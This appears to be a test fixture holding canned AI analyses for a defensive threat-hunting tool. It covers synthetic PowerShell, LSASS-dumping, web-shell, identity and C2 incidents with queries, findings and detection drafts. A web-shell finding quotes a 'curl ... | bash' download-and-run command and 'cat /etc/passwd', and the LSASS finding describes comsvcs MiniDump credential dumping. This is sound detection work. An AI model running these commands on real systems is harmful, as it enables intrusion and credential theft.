"""Prewritten model answers, for tests only.

It follows the same contract as the real LLM workflow (plan -> execute ->
analyse -> report) but returns fixed, evidence-grounded outputs for the built-in
synthetic scenarios. It lets the tests run a whole case without a key or a tenant. The app never loads it.
"""
from __future__ import annotations

from datetime import datetime, timezone
from typing import Any

from .data import DEMO_TI, SCENARIO_KEYWORDS, SCENARIOS, scenario_for_text
from app.methodology import DETECTION_OUTPUT_TYPES
from app.security import new_id, utcnow

PRIMARY_HOST = {
    "encoded_powershell": ("FIN-WS-014", "j.miller"),
    "lsass_access": ("FIN-WS-021", "r.osei"),
    "web_shell": ("WEB-PROD-03", "www-data"),
    "impossible_travel": ("FIN-LT-044", "a.novak"),
    "c2_beacon": ("OPS-WS-007", "k.nowak"),
}


def _query_templates(scenario: str) -> list[dict[str, Any]]:
    if scenario == "encoded_powershell":
        return [
            {
                "title": "Encoded PowerShell spawned by Office",
                "language_hint": "crowdstrike_cql",
                "query": "#event_simpleName=ProcessRollup2\n| ImageFileName=/.*\\\\powershell\\.exe$/i\n| CommandLine=/.*(-enc|-EncodedCommand|FromBase64String).*/i\n| table([@timestamp, ComputerName, UserName, ImageFileName, CommandLine, ParentBaseFileName])",
                "defender_query": "DeviceProcessEvents\n| where FileName =~ \"powershell.exe\"\n| where ProcessCommandLine has_any (\"-enc\", \"-EncodedCommand\", \"FromBase64String\")\n| project Timestamp, DeviceName, AccountName, FileName, ProcessCommandLine, InitiatingProcessFileName\n| take 50",
                "rationale": "Find encoded PowerShell execution and its parent process to separate Office-spawned execution from legitimate IT automation.",
                "expected_observables": ["powershell.exe with -EncodedCommand", "parent EXCEL.EXE / WINWORD.EXE", "finance workstation hostnames"],
                "disconfirming": "All encoded PowerShell processes have a documented IT parent and no external network connection.",
            },
            {
                "title": "Network connections and DNS from finance PowerShell",
                "language_hint": "crowdstrike_cql",
                "query": "#event_simpleName=NetworkConnect\n| ImageFileName=/.*powershell\\.exe$/i\n| table([@timestamp, ComputerName, UserName, ImageFileName, RemoteAddressString, RemotePort, DomainName])\n| sort(@timestamp)",
                "defender_query": "DeviceNetworkEvents\n| where InitiatingProcessFileName =~ \"powershell.exe\"\n| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, RemoteIP, RemotePort, RemoteUrl\n| order by Timestamp asc",
                "rationale": "Test whether encoded PowerShell on finance workstations establishes external command-and-control or download traffic.",
                "expected_observables": ["external IP/domain contacted by powershell.exe", "newly registered domain", "payload file creation"],
                "disconfirming": "No external network connection from the encoded PowerShell process.",
            },
            {
                "title": "Benign control: IT patch automation",
                "language_hint": "defender_kql",
                "query": "DeviceProcessEvents\n| where DeviceName startswith \"IT-WS\"\n| where FileName =~ \"powershell.exe\"\n| project Timestamp, DeviceName, AccountName, ProcessCommandLine, InitiatingProcessFileName",
                "rationale": "Establish the benign baseline for sanctioned PowerShell use so a valid finding can be distinguished from IT automation.",
                "expected_observables": ["signed IT script path", "service account", "no external destination"],
                "disconfirming": "Benign automation shows the same encoded command and external destination.",
            },
        ]
    if scenario == "lsass_access":
        return [
            {
                "title": "LSASS process access via signed Windows utilities",
                "language_hint": "crowdstrike_cql",
                "query": "#event_simpleName=ProcessRollup2\n| ImageFileName=/.*(rundll32|procdump)\\.exe$/i\n| CommandLine=/.*(lsass|comsvcs|MiniDump).*/i\n| table([@timestamp, ComputerName, UserName, ImageFileName, CommandLine, ParentBaseFileName])",
                "defender_query": "DeviceProcessEvents\n| where FileName in~ (\"rundll32.exe\", \"procdump.exe\")\n| where ProcessCommandLine has_any (\"lsass\", \"comsvcs\", \"MiniDump\")\n| project Timestamp, DeviceName, AccountName, FileName, ProcessCommandLine, InitiatingProcessFileName",
                "rationale": "Identify credential-dumping utilities invoking LSASS dump functionality.",
                "expected_observables": ["comsvcs.dll MiniDump", "lsass.dmp", "rundll32/procdump execution"],
                "disconfirming": "Every LSASS access maps to the approved backup agent and no dump file is created.",
            },
            {
                "title": "LSASS process access and dump file creation",
                "language_hint": "defender_kql",
                "query": "DeviceEvents\n| where ActionType == \"ProcessAccess\"\n| where FileName =~ \"lsass.exe\"\n| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, InitatingProcessCommandLine, GrantedAccess\n| order by Timestamp desc",
                "rationale": "Correlate process access to LSASS with the creation of a memory dump file.",
                "expected_observables": ["granted access 0x1FFFFF", "lsass.dmp created in user-writable path"],
                "disconfirming": "Only the signed backup agent has access and no dump file is written.",
            },
            {
                "title": "Benign control: approved backup service",
                "language_hint": "defender_kql",
                "query": "DeviceEvents\n| where DeviceName startswith \"BKUP\"\n| where ActionType == \"ProcessAccess\"\n| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, FileName",
                "rationale": "Baseline approved backup-agent access to LSASS.",
                "expected_observables": ["backupagent.exe", "service account", "documented backup window"],
                "disconfirming": "Backup agent produces the same dump file and command line as the suspicious host.",
            },
        ]
    if scenario == "web_shell":
        return [
            {
                "title": "Web worker spawning a shell",
                "language_hint": "crowdstrike_cql",
                "query": "#event_simpleName=ProcessRollup2\n| ParentBaseFileName=/.*(php-fpm|w3wp|nginx|apache2).*/i\n| ImageFileName=/.*(sh|bash|dash|curl|wget|id|cat)$/i\n| table([@timestamp, ComputerName, UserName, ParentBaseFileName, ImageFileName, CommandLine])",
                "defender_query": "DeviceProcessEvents\n| where InitiatingProcessFileName in~ (\"php-fpm\", \"w3wp.exe\", \"nginx\", \"apache2\")\n| where FileName in~ (\"sh\", \"bash\", \"dash\", \"curl\", \"wget\", \"id\", \"cat\")\n| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, FileName, ProcessCommandLine",
                "rationale": "Detect a web worker process spawning a shell or reconnaissance utility, a strong web-shell indicator.",
                "expected_observables": ["php-fpm -> sh -c curl | bash", "id / cat /etc/passwd", "www-data user"],
                "disconfirming": "Shell spawns map to an approved deployment job with signed artifacts and no callback.",
            },
            {
                "title": "Web shell upload path and outbound callback",
                "language_hint": "defender_kql",
                "query": "DeviceNetworkEvents\n| where InitiatingProcessFileName in~ (\"curl\", \"wget\", \"sh\", \"bash\")\n| project Timestamp, DeviceName, InitiatingProcessFileName, RemoteIP, RemotePort, RemoteUrl\n| order by Timestamp desc",
                "rationale": "Confirm outbound callback/download to the second-stage address.",
                "expected_observables": ["curl to external IP:8080", "s.sh download", "same host as shell spawn"],
                "disconfirming": "No outbound connection from the shell.",
            },
            {
                "title": "Benign control: signed deployment job",
                "language_hint": "defender_kql",
                "query": "DeviceProcessEvents\n| where DeviceName startswith \"WEB-PROD\"\n| where InitiatingProcessFileName =~ \"deployd\"\n| project Timestamp, DeviceName, AccountName, FileName, ProcessCommandLine",
                "rationale": "Compare the suspicious shell lineage with the approved deployment runner.",
                "expected_observables": ["deployd parent", "signed release.sh", "no external callback"],
                "disconfirming": "The deployment runner launches the same curl | bash command.",
            },
        ]
    if scenario == "impossible_travel":
        return [
            {
                "title": "Entra ID sign-ins and risk outcomes for the finance user",
                "language_hint": "defender_kql",
                "query": "EntraIdSignInEvents\n| where UserPrincipalName =~ \"a.novak@contoso.example\"\n| project Timestamp, UserPrincipalName, IPAddress, Location, AppDisplayName, ResultType, MFAResult, DeviceName\n| order by Timestamp asc",
                "rationale": "Establish the user's sign-in pattern and identify impossible-travel or MFA-fatigue indicators.",
                "expected_observables": ["two countries within 20 minutes", "MFA denied followed by MFA satisfied", "unknown device"],
                "disconfirming": "All sign-ins come from approved corporate egress/VPN with known devices and no failed MFA.",
            },
            {
                "title": "Mailbox rule creation and forwarding",
                "language_hint": "defender_kql",
                "query": "CloudAppEvents\n| where ActionType in (\"New-InboxRule\", \"Set-InboxRule\")\n| project Timestamp, AccountObjectId, UserPrincipalName, RawEventData, IPAddress\n| order by Timestamp desc",
                "rationale": "Confirm persistence through a hidden inbox rule and external forwarding.",
                "expected_observables": ["rule name '.'", "forward to external address", "source IP matches risky sign-in"],
                "disconfirming": "Rule was created by the user from an approved device with no external forwarding.",
            },
            {
                "title": "Benign control: approved corporate VPN sign-in",
                "language_hint": "defender_kql",
                "query": "EntraIdSignInEvents\n| where UserPrincipalName =~ \"b.lindqvist@contoso.example\"\n| project Timestamp, UserPrincipalName, IPAddress, Location, AppDisplayName, ResultType, MFAResult, DeviceName",
                "rationale": "Baseline a normal sign-in from an approved corporate VPN address.",
                "expected_observables": ["approved IP range", "MFA satisfied", "known device"],
                "disconfirming": "Benign sign-in also shows impossible travel and external mailbox forwarding.",
            },
        ]
    return [
        {
            "title": "Sideloaded process loading an unsigned DLL",
            "language_hint": "crowdstrike_cql",
            "query": "#event_simpleName=ImageLoad\n| ImageLoaded=/.*\\\\Temp\\\\.*\\.dll$/i\n| table([@timestamp, ComputerName, UserName, ImageFileName, ImageLoaded, SignatureStatus])",
            "defender_query": "DeviceImageLoadEvents\n| where FolderPath has \"\\\\Temp\\\\\"\n| where FileName endswith \".dll\"\n| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, FolderPath, FileName, IsSigned",
            "rationale": "Identify DLL sideloading from a user-writable temporary directory.",
            "expected_observables": ["updater.exe from Temp", "version.dll unsigned", "operations workstation"],
            "disconfirming": "All loaded DLLs are signed and located in the vendor installation directory.",
        },
        {
            "title": "Periodic network connections from sideloaded process",
            "language_hint": "defender_kql",
            "query": "DeviceNetworkEvents\n| where InitiatingProcessFileName =~ \"updater.exe\"\n| project Timestamp, DeviceName, InitiatingProcessFileName, RemoteIP, RemotePort, RemoteUrl\n| order by Timestamp asc",
            "rationale": "Measure connection cadence to the newly registered domain.",
            "expected_observables": ["five-minute interval", "newly registered domain", "updater.exe in Temp"],
            "disconfirming": "Connections follow a documented 24-hour vendor update schedule with a signed updater.",
        },
        {
            "title": "Benign control: signed vendor updater",
            "language_hint": "defender_kql",
            "query": "DeviceNetworkEvents\n| where InitiatingProcessFileName =~ \"vendorupdater.exe\"\n| project Timestamp, DeviceName, InitiatingProcessFileName, RemoteUrl, RemoteIP\n| order by Timestamp asc",
            "rationale": "Baseline approved updater traffic for comparison.",
            "expected_observables": ["signed binary", "approved vendor domain", "24-hour cadence"],
            "disconfirming": "The vendor updater shows the same five-minute cadence and unsigned DLL load.",
        },
    ]


def _scenario(case: dict[str, Any]) -> str:
    data = case.get("data") or {}
    text = " ".join(str(data.get(k) or "") for k in ("hypothesis", "question", "alert_source", "description", "scenario")) + " " + case.get("title", "")
    low = text.lower()
    for sc, words in SCENARIO_KEYWORDS:
        if any(w in low for w in words):
            return sc
    if data.get("scenario") in SCENARIOS:
        return data["scenario"]
    return scenario_for_text(text)


def _plan(case: dict[str, Any], connector: dict[str, Any] | None, allowed_mcp_tools: list[dict[str, Any]]) -> dict[str, Any]:
    sc = _scenario(case)
    s = SCENARIOS[sc]
    host, _user = PRIMARY_HOST[sc]
    queries = []
    for q in _query_templates(sc):
        language = "defender_kql" if (connector and connector.get("kind") == "defender") else "crowdstrike_cql"
        text = q["defender_query"] if language == "defender_kql" else q["query"]
        queries.append({
            "title": q["title"],
            "language": language,
            "query": text,
            "rationale": q["rationale"],
            "expected_observables": q["expected_observables"],
            "disconfirming": q["disconfirming"],
            "hypothesis_id": "H1",
        })
    mcp_requests = []
    if any(t.get("name") == "get_asset_owner" for t in allowed_mcp_tools):
        mcp_requests.append({"tool": "get_asset_owner", "arguments": {"hostname": host}, "purpose": "Identify the business owner of the affected host for scoping and escalation."})
    return {
        "scenario": sc,
        "hypotheses": [{
            "id": "H1",
            "statement": data_hypothesis(case, sc),
            "technique_ids": s["technique_ids"],
            "data_sources": ["Endpoint process and network telemetry", "Identity sign-in logs" if sc == "impossible_travel" else "EDR process/network telemetry"],
            "disproof": (case.get("data") or {}).get("disproving_condition") or s["disproving_condition"],
            "status": "testing",
            "evidence_ids": [],
        }],
        "plan": {
            "summary": f"Test {s['title'].lower()} with three read-only queries: primary behaviour, corroboration, and a benign control.",
            "assumptions": [
                "Evidence returned by the read-only connector is authoritative for this run.",
                "ATT&CK technique mapping is provisional until confirmed by a human reviewer.",
                "Indicators extracted from scoped evidence are enriched with enabled threat-intelligence providers (up to the run budget).",
            ],
            "data_requirements": [
                "Endpoint process creation and network telemetry for the in-scope hosts.",
                "Identity sign-in and mail rule audit logs when the hypothesis touches identity.",
                "A benign baseline/control to test disconfirming evidence.",
            ],
            "time_range": (case.get("data") or {}).get("time_range") or "7d",
            "escalation_contact": (case.get("data") or {}).get("escalation_contact") or "Incident Response on-call",
            "planned_queries": queries,
            "mcp_requests": mcp_requests,
            "intel_requests": s["iocs"],
        },
    }


def data_hypothesis(case: dict[str, Any], sc: str) -> str:
    data = case.get("data") or {}
    return data.get("hypothesis") or SCENARIOS[sc]["hypothesis"]


def _first(evidence: list[dict[str, Any]]) -> list[str]:
    return [e["id"] for e in evidence[:3]]


def _finding(fid: str, title: str, severity: str, confidence: str, status: str, summary: str, techniques: list[str], evidence_ids: list[str], entities: list[dict[str, str]], iocs: list[dict[str, str]] | None = None) -> dict[str, Any]:
    return {
        "id": fid,
        "title": title,
        "severity": severity,
        "confidence": confidence,
        "status": status,
        "summary": summary,
        "technique_ids": techniques,
        "evidence_ids": evidence_ids,
        "counter_evidence_ids": [],
        "confidence_rationale": f"{confidence.capitalize()} confidence from the cited telemetry rows and benign control comparison.",
        "alternative_explanations": ["Benign administrative or user activity was considered against the benign control rows."],
        "evidence_quotes": [],
        "entities": entities,
        "iocs": iocs or [],
        "recorded_at": utcnow(),
    }


def _analysis(case: dict[str, Any], evidence: list[dict[str, Any]], intel: list[dict[str, Any]]) -> dict[str, Any]:
    sc = _scenario(case)
    s = SCENARIOS[sc]
    host, user = PRIMARY_HOST[sc]
    ev = _first(evidence)
    all_ev = [e["id"] for e in evidence]
    findings: list[dict[str, Any]] = []
    timeline: list[dict[str, Any]] = []
    gaps: list[dict[str, Any]] = []
    detections: list[dict[str, Any]] = []
    entities: list[dict[str, str]] = [{"type": "host", "value": host}, {"type": "user", "value": user}]
    root_cause = ""
    impact = ""
    outcome = "probable_malicious"
    severity = "high"
    response_actions: list[dict[str, Any]] = []

    if sc == "encoded_powershell":
        findings.append(_finding(
            "F1", "Office-spawned encoded PowerShell downloads and runs a payload on FIN-WS-014", "high", "high", "confirmed",
            "EXCEL.EXE opened an invoice workbook and spawned hidden encoded PowerShell. The process resolved and connected to cdn-sync-update.com (185.220.101.42) over HTTPS, wrote inv_2026.exe to the user's Temp folder, and executed it. The encoded PowerShell on IT-WS-002 is a separate, documented IT automation pattern with no external connection.",
            ["T1059.001", "T1204.002", "T1105"], ev,
            [{"type": "host", "value": host}, {"type": "user", "value": user}, {"type": "domain", "value": "cdn-sync-update.com"}, {"type": "ip", "value": "185.220.101.42"}],
            [{"type": "domain", "value": "cdn-sync-update.com"}, {"type": "ip", "value": "185.220.101.42"}, {"type": "sha256", "value": "8f14e45fceea167a5a36dedd4bea2543c0f4f7a4f1c7b1e2c9e1e6d1a2b3c4d5"}],
        ))
        findings.append(_finding(
            "F2", "Encoded PowerShell on IT-WS-002 is a benign control", "info", "high", "ruled_out",
            "IT-WS-002 runs encoded PowerShell from a service account under services.exe with a documented monthly patch script and no external connection. This is consistent with approved IT automation and should be baselined, not escalated.",
            [], ev[2:3] or ev,
            [{"type": "host", "value": "IT-WS-002"}, {"type": "user", "value": "svc_patch"}],
        ))
        timeline = [
            {"timestamp": "2026-12-18T09:12:03Z", "description": "EXCEL.EXE opens Invoice_Dec2026.xlsm from Downloads.", "host": host, "actor": user, "evidence_ids": ev[:1]},
            {"timestamp": "2026-12-18T09:12:07Z", "description": "EXCEL.EXE spawns hidden encoded PowerShell.", "host": host, "actor": user, "evidence_ids": ev[:1]},
            {"timestamp": "2026-12-18T09:12:09Z", "description": "PowerShell resolves cdn-sync-update.com and connects to 185.220.101.42:443.", "host": host, "actor": user, "evidence_ids": ev[:2]},
            {"timestamp": "2026-12-18T09:12:14Z", "description": "inv_2026.exe written to AppData\\Local\\Temp and executed.", "host": host, "actor": user, "evidence_ids": ev[:1]},
        ]
        detections = [
            {"type": "scheduled_search", "target_platform": "CrowdStrike Falcon NG-SIEM", "language": "crowdstrike_cql", "title": "Office process spawning encoded PowerShell", "rule_text": "#event_simpleName=ProcessRollup2\n| ImageFileName=/.*\\\\powershell\\.exe$/i\n| CommandLine=/.*(-enc|-EncodedCommand|FromBase64String).*/i\n| ParentBaseFileName=/.*(excel|winword|powerpnt|outlook)\\.exe$/i\n| table([@timestamp, ComputerName, UserName, ImageFileName, CommandLine, ParentBaseFileName])", "summary": "High-signal endpoint behaviour observed in F1. Validate field names in your tenant before enabling."},
            {"type": "custom_ioa", "target_platform": "CrowdStrike Falcon Insight XDR", "language": "falcon_ioa", "title": "Office application spawning PowerShell with encoded command", "rule_text": "Rule type: Process Creation\nParent Image Filename: (excel|winword|powerpnt|outlook)\\.exe\nImage Filename: powershell\\.exe\nCommand Line: .*-(enc|EncodedCommand|e).*", "summary": "Precise endpoint behaviour for real-time detection; deploy in detect mode after testing. Generated as a draft only."},
        ]
        gaps = [
            {"data_source": "Email gateway / attachment telemetry", "gap": "The source of Invoice_Dec2026.xlsm is not in this evidence set.", "impact": "Initial delivery vector is unconfirmed.", "recommendation": "Query mail security logs for the attachment filename and sender around 2026-12-18 08:30–09:15 UTC."},
            {"data_source": "Proxy / DNS full logs", "gap": "Only EDR-observed DNS and connections were reviewed in this run.", "impact": "Other hosts beaconing to cdn-sync-update.com may be missed.", "recommendation": "Run the domain sweep across proxy, DNS and SIEM telemetry."},
        ]
        outcome = "escalated"
        root_cause = "A macro-enabled Excel workbook opened on FIN-WS-014 spawned hidden encoded PowerShell that downloaded and executed a payload from cdn-sync-update.com."
        impact = "Confirmed user-level code execution on a finance workstation; credential and data impact not yet determined."
        response_actions = [
            {"action": "isolate_host", "target": host, "rationale": "Prevent further C2 and lateral movement while preserving volatile evidence.", "blast_radius": "User loses network access on FIN-WS-014.", "rollback": "Release isolation in the Falcon console once forensic image and memory capture are complete.", "executed": False, "requires_human_authorisation": True},
            {"action": "block_domain", "target": "cdn-sync-update.com", "rationale": "Stop additional hosts from reaching the confirmed payload/C2 domain.", "blast_radius": "Low; confirm no business-critical use before blocking.", "rollback": "Remove the domain indicator from the block list.", "executed": False, "requires_human_authorisation": True},
            {"action": "block_hash", "target": "8f14e45fceea167a5a36dedd4bea2543c0f4f7a4f1c7b1e2c9e1e6d1a2b3c4d5", "rationale": "Prevent execution of the downloaded payload on other hosts.", "blast_radius": "Low for a confirmed payload hash.", "rollback": "Remove indicator if a false positive is discovered after validation.", "executed": False, "requires_human_authorisation": True},
        ]
    elif sc == "lsass_access":
        findings.append(_finding(
            "F1", "LSASS credential dumping via comsvcs.dll MiniDump on FIN-WS-021", "high", "high", "confirmed",
            "cmd.exe launched rundll32.exe with comsvcs.dll, MiniDump against LSASS process ID 684, then wrote a 50 MB lsass.dmp file to C:\\Users\\Public. Access to LSASS memory with MiniDump and a user-writable dump path is consistent with credential dumping. The backup server access is a separate, documented backup-agent pattern with no dump file.",
            ["T1003.001", "T1218.011"], ev,
            [{"type": "host", "value": host}, {"type": "user", "value": user}, {"type": "file", "value": "C:\\Users\\Public\\lsass.dmp"}],
        ))
        findings.append(_finding(
            "F2", "LSASS access on BKUP-SRV-01 is attributable to the backup agent", "info", "high", "ruled_out",
            "The LSASS process access on BKUP-SRV-01 comes from backupagent.exe under the backup service account and writes registry hive backup files, not a memory dump. This matches the documented backup pattern and is ruled out as credential dumping.",
            [], ev[2:3] or ev, [{"type": "host", "value": "BKUP-SRV-01"}, {"type": "user", "value": "svc_backup"}],
        ))
        timeline = [
            {"timestamp": "2026-12-19T22:41:24Z", "description": "rundll32.exe invoked comsvcs.dll MiniDump against LSASS (PID 684).", "host": host, "actor": user, "evidence_ids": ev[:1]},
            {"timestamp": "2026-12-19T22:41:25Z", "description": "ProcessAccess event: granted access 0x1FFFFF from rundll32.exe to lsass.exe.", "host": host, "actor": user, "evidence_ids": ev[:2]},
            {"timestamp": "2026-12-19T22:41:29Z", "description": "lsass.dmp written to C:\\Users\\Public (52,428,800 bytes).", "host": host, "actor": user, "evidence_ids": ev[:1]},
        ]
        detections = [
            {"type": "custom_ioa", "target_platform": "CrowdStrike Falcon Insight XDR", "language": "falcon_ioa", "title": "LSASS access followed by dump file creation via comsvcs", "rule_text": "Rule type: Process Creation\nImage Filename: rundll32\\.exe\nCommand Line: .*comsvcs\\.dll.*MiniDump.*", "summary": "Detect LSASS dump behaviour through signed Windows utilities; tune against backup agents."},
            {"type": "correlation_rule", "target_platform": "CrowdStrike Falcon NG-SIEM", "language": "crowdstrike_cql", "title": "LSASS process access plus dump file creation on same host", "rule_text": "Correlate ProcessAccess to lsass.exe with FileCreate matching *.dmp within 60 seconds on the same host; exclude approved backup service accounts only after review.", "summary": "Correlation draft; confirm field names and exclusion scope before deployment."},
        ]
        gaps = [
            {"data_source": "Credential use telemetry", "gap": "No authentication logs after the dump were included.", "impact": "Cannot confirm whether dumped credentials were used.", "recommendation": "Hunt for new logons, NTLM authentication or lateral movement from FIN-WS-021 in the following 24 hours."},
        ]
        outcome = "escalated"
        root_cause = "A user on FIN-WS-021 executed rundll32.exe comsvcs.dll MiniDump to dump LSASS memory to C:\\Users\\Public\\lsass.dmp."
        impact = "Credential material on FIN-WS-021 must be treated as compromised; lateral movement is not yet established."
        response_actions = [
            {"action": "isolate_host", "target": host, "rationale": "Contain a confirmed credential-dumping host.", "blast_radius": "User loses network access on FIN-WS-021.", "rollback": "Release isolation after forensic capture and credential rotation.", "executed": False, "requires_human_authorisation": True},
            {"action": "disable_user", "target": user, "rationale": "Prevent use of potentially compromised credentials while reset is coordinated.", "blast_radius": "User cannot sign in until reset.", "rollback": "Re-enable and require password reset plus MFA re-registration.", "executed": False, "requires_human_authorisation": True},
        ]
    elif sc == "web_shell":
        findings.append(_finding(
            "F1", "Web shell on WEB-PROD-03 spawning shell and downloading second stage", "critical", "high", "confirmed",
            "php-fpm on WEB-PROD-03 spawned /bin/sh -c curl -fsSL http://45.148.10.77:8080/s.sh | bash, followed by bash, id and cat /etc/passwd as www-data. An HTTP POST to /uploads/avatar.php preceded the activity by about 90 seconds. The deployment process on WEB-PROD-04 has a separate signed lineage and no external callback.",
            ["T1505.003", "T1059.004", "T1105"], ev,
            [{"type": "host", "value": host}, {"type": "user", "value": user}, {"type": "ip", "value": "45.148.10.77"}, {"type": "url", "value": "http://45.148.10.77:8080/s.sh"}],
            [{"type": "ip", "value": "45.148.10.77"}, {"type": "url", "value": "http://45.148.10.77:8080/s.sh"}],
        ))
        findings.append(_finding(
            "F2", "Deployment process on WEB-PROD-04 is a benign control", "info", "high", "ruled_out",
            "WEB-PROD-04 shows a bash process launched by deployd with a signed release script and no external connection. This is consistent with the approved deployment pipeline.",
            [], ev[2:3] or ev, [{"type": "host", "value": "WEB-PROD-04"}],
        ))
        timeline = [
            {"timestamp": "2026-12-20T03:13:40Z", "description": "HTTP POST to /uploads/avatar.php from 198.51.100.23 (precursor).", "host": host, "actor": "www-data", "evidence_ids": ev[:1]},
            {"timestamp": "2026-12-20T03:14:02Z", "description": "php-fpm spawns /bin/sh -c curl ... | bash.", "host": host, "actor": "www-data", "evidence_ids": ev[:1]},
            {"timestamp": "2026-12-20T03:14:14Z", "description": "bash runs id and cat /etc/passwd.", "host": host, "actor": "www-data", "evidence_ids": ev[:2]},
        ]
        detections = [
            {"type": "scheduled_search", "target_platform": "CrowdStrike Falcon NG-SIEM", "language": "crowdstrike_cql", "title": "Web worker spawning shell or download utility", "rule_text": "#event_simpleName=ProcessRollup2\n| ParentBaseFileName=/.*(php-fpm|nginx|apache2|httpd).*/i\n| ImageFileName=/.*(sh|bash|dash|curl|wget)$/i\n| table([@timestamp, ComputerName, UserName, ParentBaseFileName, ImageFileName, CommandLine])", "summary": "Scheduled search draft from F1; tune against deployment jobs."},
            {"type": "custom_ioc", "target_platform": "CrowdStrike Falcon IOC Management", "language": "ioc", "title": "Second-stage host and URL indicators", "rule_text": "45.148.10.77 (ipv4, detect)\nhttp://45.148.10.77:8080/s.sh (url, detect)\nNote: IOCs are not retroactive; scope to appropriate host groups and review before deployment.", "summary": "Detect-only indicators derived from F1; do not enable prevent mode."},
        ]
        gaps = [
            {"data_source": "Web server access log / WAF", "gap": "The upload request in the demo evidence is synthetic and not collected from a real web server connector.", "impact": "Initial access payload and actor attribution are incomplete.", "recommendation": "Collect nginx/Apache access logs and WAF telemetry for /uploads/avatar.php around the window; preserve a disk image before remediation."},
        ]
        outcome = "escalated"
        root_cause = "A web shell at /uploads/avatar.php on WEB-PROD-03 allowed command execution as www-data; the actor downloaded a second-stage script from 45.148.10.77:8080."
        impact = "Critical internet-facing host compromised. Local file disclosure is confirmed; privilege escalation and lateral movement are not yet determined."
        response_actions = [
            {"action": "isolate_host", "target": host, "rationale": "Stop C2 and prevent lateral movement from the compromised internet-facing server.", "blast_radius": "Customer-facing web service on WEB-PROD-03 becomes unavailable; failover should be confirmed first.", "rollback": "Return host to load balancer only after reimage and validation.", "executed": False, "requires_human_authorisation": True},
            {"action": "block_ip", "target": "45.148.10.77", "rationale": "Block confirmed second-stage host at egress and perimeter.", "blast_radius": "Low; confirm no approved service uses the address.", "rollback": "Remove the block after verification.", "executed": False, "requires_human_authorisation": True},
        ]
    elif sc == "impossible_travel":
        findings.append(_finding(
            "F1", "Impossible travel and MFA fatigue lead to malicious inbox rule for a.novak", "high", "high", "confirmed",
            "a.novak signed in from Warsaw (192.0.2.15, FIN-LT-044) and 19 minutes later from Lagos (91.92.240.88, unknown device). The first Lagos attempt was denied MFA and a second attempt succeeded one minute later. Two minutes after that, an inbox rule named '.' forwarding to archive@external-example.com was created from the same Lagos IP. The b.lindqvist sign-in from Amsterdam is an approved corporate VPN pattern.",
            ["T1078.004", "T1621", "T1114.003"], ev,
            [{"type": "user", "value": "a.novak@contoso.example"}, {"type": "ip", "value": "91.92.240.88"}, {"type": "email", "value": "archive@external-example.com"}],
            [{"type": "ip", "value": "91.92.240.88"}],
        ))
        findings.append(_finding(
            "F2", "b.lindqvist sign-in from Amsterdam is a benign control", "info", "high", "ruled_out",
            "b.lindqvist signed in from 192.0.2.10 (approved corporate VPN range) with MFA satisfied on the known device FIN-LT-019. No inbox rule or suspicious follow-on activity is present.",
            [], ev[2:3] or ev, [{"type": "user", "value": "b.lindqvist@contoso.example"}],
        ))
        timeline = [
            {"timestamp": "2026-12-21T08:02:11Z", "description": "Legitimate Warsaw sign-in for a.novak on FIN-LT-044.", "host": "FIN-LT-044", "actor": "a.novak", "evidence_ids": ev[:1]},
            {"timestamp": "2026-12-21T08:21:40Z", "description": "Lagos sign-in from 91.92.240.88 on unknown device; MFA denied.", "host": "unknown", "actor": "a.novak", "evidence_ids": ev[:1]},
            {"timestamp": "2026-12-21T08:22:03Z", "description": "Second Lagos sign-in succeeds with MFA satisfied.", "host": "unknown", "actor": "a.novak", "evidence_ids": ev[:1]},
            {"timestamp": "2026-12-21T08:24:19Z", "description": "Inbox rule '.' forwards mail to archive@external-example.com.", "host": "unknown", "actor": "a.novak", "evidence_ids": ev[:2]},
        ]
        detections = [
            {"type": "correlation_rule", "target_platform": "Microsoft Defender XDR / Entra ID", "language": "defender_kql", "title": "Risky sign-in followed by external inbox rule creation", "rule_text": "EntraIdSignInEvents\n| where ResultType == \"Success\"\n| join kind=inner (CloudAppEvents | where ActionType in (\"New-InboxRule\", \"Set-InboxRule\")) on $left.UserPrincipalName == $right.UserPrincipalName\n| where RawEventData has \"ForwardTo\" and not(IPAddress in (approved_corporate_ips))\n| project Timestamp, UserPrincipalName, IPAddress, Location, RuleName\n// Draft: join syntax and thresholds must be validated in your tenant.", "summary": "Cross-source identity + mail correlation draft based on F1."},
        ]
        gaps = [
            {"data_source": "Mail flow / unified audit log", "gap": "Mailbox forwarding events and any messages accessed or read by the external address are not in evidence.", "impact": "Data exposure volume is unknown.", "recommendation": "Search unified audit log for the forwarding rule and mailbox access between 08:22 and containment."},
            {"data_source": "MFA method enrollment audit", "gap": "No authentication-method change events were collected.", "impact": "Persistence through a new MFA method cannot be excluded.", "recommendation": "Review authentication-method changes for the user and any new device registrations."},
        ]
        outcome = "escalated"
        root_cause = "The a.novak account was accessed from Lagos after an MFA fatigue attempt, and the actor created an external forwarding inbox rule."
        impact = "Confirmed mailbox compromise and potential email data exfiltration; no endpoint compromise is evidenced."
        response_actions = [
            {"action": "revoke_sessions", "target": "a.novak@contoso.example", "rationale": "Invalidate stolen session tokens before further mailbox access.", "blast_radius": "User must sign in again.", "rollback": "Not required; user re-authenticates after password reset.", "executed": False, "requires_human_authorisation": True},
            {"action": "disable_user", "target": "a.novak@contoso.example", "rationale": "Temporarily block access while credentials and MFA methods are reset.", "blast_radius": "User cannot access corporate resources.", "rollback": "Re-enable after password reset and MFA re-registration.", "executed": False, "requires_human_authorisation": True},
        ]
    else:  # c2_beacon
        findings.append(_finding(
            "F1", "DLL sideloading and periodic HTTPS C2 beacon on OPS-WS-007", "high", "high", "confirmed",
            "updater.exe ran from the user's Temp directory, loaded an unsigned version.dll from the same folder, resolved telemetry-sync-update.com, and connected to 193.32.162.90:443 three times at five-minute intervals. The vendor updater on OPS-WS-012 is signed, uses the approved vendor domain and has a normal update cadence.",
            ["T1574.001", "T1071.001", "T1573.002"], ev,
            [{"type": "host", "value": host}, {"type": "user", "value": user}, {"type": "domain", "value": "telemetry-sync-update.com"}, {"type": "ip", "value": "193.32.162.90"}],
            [{"type": "domain", "value": "telemetry-sync-update.com"}, {"type": "ip", "value": "193.32.162.90"}],
        ))
        findings.append(_finding(
            "F2", "Vendor updater on OPS-WS-012 is a benign control", "info", "high", "ruled_out",
            "OPS-WS-012 runs vendorupdater.exe as a signed binary and connects to updates.vendor-example.com. No unsigned DLL load or five-minute cadence is present.",
